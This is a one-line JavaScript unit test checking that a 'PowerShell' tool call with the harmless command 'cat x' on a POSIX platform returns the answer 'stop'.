test('a tool with no reading stops', POSIX, () => assert.strictEqual(tool('PowerShell', { command: 'cat x' }).answer, 'stop'));
